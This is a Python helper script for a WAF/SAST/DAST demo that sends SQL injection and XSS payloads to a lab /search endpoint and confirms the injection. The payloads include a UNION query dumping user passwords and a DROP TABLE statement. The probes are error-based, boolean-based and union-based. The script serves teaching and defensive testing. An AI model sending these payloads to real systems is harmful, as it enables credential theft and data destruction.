#!/usr/bin/env python3
"""Helper for docs/DEMO-SCRIPT-WAF-SAST-DAST.md (the SQL injection story on GET /search?q=).

  attack   send attack traffic so a WAF has something to log (step 1)
  confirm  DAST-style confirmation test for the SQLi on /search (steps 3 and 5)

Targets localhost by default. Set WEB_URL to point at the WAF address once it is in front.
Only run it against the lab.
"""
import os
import sys

import requests

WEB = os.environ.get("WEB_URL", "http://127.0.0.1:8080").rstrip("/")
PATH = "/search"
PARAM = "q"

ATTACKS = [
    ("tautology", "' OR 1=1 OR name LIKE '"),
    ("union dump", "' UNION SELECT id,username,password,email FROM users--"),
    ("error probe", "'"),
    ("stacked comment", "x'; DROP TABLE users;--"),
    ("reflected XSS", "<script>alert(1)</script>"),
]


def get(value):
    return requests.get(WEB + PATH, params={PARAM: value}, timeout=10)


def attack():
    print(f"Sending {len(ATTACKS)} attack requests to {WEB}{PATH}\n")
    for name, payload in ATTACKS:
        try:
            r = get(payload)
            print(f"  {name:<16} HTTP {r.status_code}  {len(r.text):>6} bytes  {payload}")
        except requests.RequestException as exc:
            print(f"  {name:<16} ERROR {exc}")


def confirm():
    """Three checks a DAST engine would generate for a string-built SQL query."""
    print(f"SQL injection confirmation test: GET {WEB}{PATH}?{PARAM}=...\n")
    steps = []  # (label, passed, detail)
    try:
        base = get("Trail")
        err = get("'")
        true_r = get("zzzz%' OR 1=1 OR name LIKE '")     # boolean-based: should return every product
        false_r = get("zzzz%' AND 1=2 AND name LIKE '")   # boolean-based: should return none
        union = get("zzzz' UNION SELECT 1,'dast-marker-7f3a','x','y'--")
    except requests.RequestException as exc:
        print(f"Target unreachable: {exc}")
        return 2
    blocked = [r.status_code for r in (err, true_r, false_r, union) if r.status_code in (403, 406, 429)]
    if len(blocked) == 4:
        print("BLOCKED: all four injection probes were rejected before reaching the app "
              f"(HTTP {sorted(set(blocked))}). Baseline search still HTTP {base.status_code}.")
        return 0
    steps.append(("error-based: a lone quote leaks the SQL", "sqlite3" in err.text.lower() or "syntax error" in err.text.lower()
                  or "-- query:" in err.text, "database error echoed with the query"))
    steps.append(("boolean-based: OR 1=1 widens results", "Trail Jacket" in true_r.text and "Trail Jacket" not in false_r.text,
                  "true condition returns products, false condition returns none"))
    steps.append(("union-based: attacker row appears in the page", "dast-marker-7f3a" in union.text,
                  "injected marker rendered in results"))
    for label, ok, detail in steps:
        print(f"  [{'VULNERABLE' if ok else 'not seen  '}] {label:<48} {detail if ok else ''}")
    hits = sum(ok for _, ok, _ in steps)
    print(f"\n{'CONFIRMED' if hits else 'NOT REPRODUCED'}: {hits}/3 injection techniques work on {PATH}?{PARAM}")
    return 1 if hits else 0


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else ""
    if cmd == "attack":
        attack()
    elif cmd == "confirm":
        sys.exit(confirm())
    else:
        print(__doc__)
        sys.exit(2)
